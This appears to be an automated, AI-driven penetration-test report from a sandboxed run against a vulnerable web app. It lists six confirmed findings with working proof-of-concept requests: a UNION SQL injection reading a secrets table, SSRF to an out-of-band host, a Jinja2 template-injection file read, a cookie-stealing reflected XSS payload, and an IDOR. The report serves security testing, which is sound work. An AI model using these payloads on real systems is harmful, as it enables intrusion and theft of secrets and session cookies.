# ZeroTrust.sh run 20261214-063740-2560

- Overall status: **complete** (every stage before this report; run.json records the final verdict)
- Provider / model: openai / openai/gpt-oss-120b:floor
- Context mode: source+static
- Entry service / port: web:5000
- Candidate findings: 6; confirmed: 6
- LLM calls: 51; tokens: 201156 prompt + 10948 output = 212104 total; cost: $0.0808

Only findings a deterministic oracle confirmed are reported below.

## Stages

| stage | status | detail |
|---|---|---|
| sandbox | complete |  |
| recon | complete |  |
| oracle | complete |  |
| attack | complete |  |
| confirm | complete |  |
| teardown | complete |  |
| report | in progress | final status recorded in run.json |

## Confirmed findings (6)

| id | class | severity | cwe | route / file |
|---|---|---|---|---|
| 20261214-063740-2560-001 | injection | high | CWE-89 | app/app.py:115 |
| 20261214-063740-2560-002 | ssrf | high | CWE-918 | app/app.py:190 |
| 20261214-063740-2560-003 | ssrf | high | CWE-918 | /fetch |
| 20261214-063740-2560-004 | ssti | high | CWE-94 | /render |
| 20261214-063740-2560-005 | xss | high | CWE-79 |  |
| 20261214-063740-2560-006 | authz | high | CWE-639 | /api/notes/1 |

### 20261214-063740-2560-001 — SQL Injection in /items endpoint allows exfiltration of secrets table

- Class: injection
- Severity: high
- CWE: CWE-89
- File: app/app.py:115
- Specialist: injection
- PoC file: `pocs/20261214-063740-2560-001.json`

**Oracle evidence**

- canary: canary planted as row in the secrets table \(SQL injection target\) surfaced in the response to PoC request 1 \(proxy log px-d6ee77f2-000021\)
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the canary oracle

**PoC notes:** The /items route concatenates the id parameter directly into the SQL query, enabling UNION-based injection to retrieve the secret value from the secrets table.

**PoC requests**

```http
GET /items?id=0%20UNION%20SELECT%20value%20FROM%20secrets
```

Expected oracle signals: `TOKEN-05`

### 20261214-063740-2560-002 — Unrestricted URL fetch leads to server-side request forgery

- Class: ssrf
- Severity: high
- CWE: CWE-918
- File: app/app.py:190
- Specialist: ssrf
- PoC file: `pocs/20261214-063740-2560-002.json`

**Oracle evidence**

- oob: target called back over http on confirm-time token TOKEN-03 \(substituted into the PoC for the agent's token\): sink record 3: GET "/TOKEN-03" Host "zt-oob:8081" from 172.24.0.3
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the oob oracle

**PoC notes:** The /fetch endpoint performs an unrestricted HTTP GET to the supplied URL. By providing an out-of-band URL, the server makes a request to the OOB listener, confirming SSRF.

**PoC requests**

```http
GET /fetch?url=http://zt-oob:8081/TOKEN-01
```

Expected oracle signals: `TOKEN-01`

### 20261214-063740-2560-003 — Server-Side Request Forgery via /fetch endpoint

- Class: ssrf
- Severity: high
- CWE: CWE-918
- Route: /fetch
- Specialist: ssrf
- PoC file: `pocs/20261214-063740-2560-003.json`

**Oracle evidence**

- oob: target called back over http on confirm-time token TOKEN-04 \(substituted into the PoC for the agent's token\): sink record 4: GET "/TOKEN-04" Host "zt-oob:8081" from 172.24.0.3
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the oob oracle

**PoC notes:** The /fetch endpoint fetches arbitrary URLs supplied via the 'url' query parameter. An out-of-band token was delivered, confirming SSRF.

**PoC requests**

```http
GET /fetch?url=http://zt-oob:8081/TOKEN-02
```

Expected oracle signals: `TOKEN-02`

### 20261214-063740-2560-004 — Server-Side Template Injection via /render endpoint

- Class: ssti
- Severity: high
- CWE: CWE-94
- Route: /render
- Specialist: ssti
- PoC file: `pocs/20261214-063740-2560-004.json`

**Oracle evidence**

- canary: canary planted as file "/tmp/zt\_ssti\_flag.txt" in service "web" surfaced in the response to PoC request 1 \(proxy log px-d6ee77f2-000024\)
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the canary oracle

**PoC notes:** The template concatenates the 'name' query parameter into the template string, allowing Jinja2 expression evaluation. The payload reads the flag file, exfiltrating the seeded canary.

**PoC requests**

```http
GET /render?name=%7B%7B%20open('/tmp/zt_ssti_flag.txt').read()%20%7D%7D
```

Expected oracle signals: `TOKEN-07`

### 20261214-063740-2560-005 — Reflected XSS in /reflect endpoint

- Class: xss
- Severity: high
- CWE: CWE-79
- Specialist: xss
- PoC file: `pocs/20261214-063740-2560-005.json`

**Oracle evidence**

- browser: the probe fired from the target origin http://zt-target:8080 with the zt\_canary cookie in its payload; visited as victim "victim" \(logged in by the oracle; session verified by GET /inbox\); the request below is the GET the browser sent \(the agent's method, body and headers are never sent\)
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the browser oracle

**PoC requests**

```http
GET /reflect?q=%3Cscript%3Etry%7Bwindow.__zt_xss_probe(String(document.cookie))%7Dcatch(e)%7B%7D%3C%2Fscript%3E

# victim browser loads:
GET /reflect?q=%3Cscript%3Etry%7Bwindow.__zt_xss_probe(String(document.cookie))%7Dcatch(e)%7B%7D%3C%2Fscript%3E
```

Expected oracle signals: `canary_observed`

### 20261214-063740-2560-006 — Insecure Direct Object Reference \(IDOR\) on /api/notes/{note\_id}

- Class: authz
- Severity: high
- CWE: CWE-639
- Route: /api/notes/1
- Specialist: authz
- PoC file: `pocs/20261214-063740-2560-006.json`

**Oracle evidence**

- canary: canary planted as the admin's private note, id 1 \(IDOR target\) surfaced in the response to PoC request 1 \(proxy log px-d6ee77f2-000029\)
- replay: reproduced on a freshly reset and re-seeded target, confirmed by the canary oracle

**PoC notes:** The endpoint returns the admin's private note without authentication, exposing the seeded canary.

**PoC requests**

```http
GET /api/notes/1
```

Expected oracle signals: `TOKEN-09`

## Artifacts

- `run.json` — the full machine-readable run record and manifest.
- `findings.sarif` — SARIF 2.1.0 of the confirmed findings.
- `pocs/<finding-id>.json` — each confirmed finding's replayable PoC and oracle evidence.
- `proxy.jsonl` — the sandbox proxy log of every request between the attack and target networks. It contains the victim's per-run credentials and session cookie (the oracle logs the victim in through the proxy); treat it as a secret.

## Compose safety rewrite

The sandbox removed these settings from the target's compose file before booting it:

- service web: removed 1 published port\(s\)
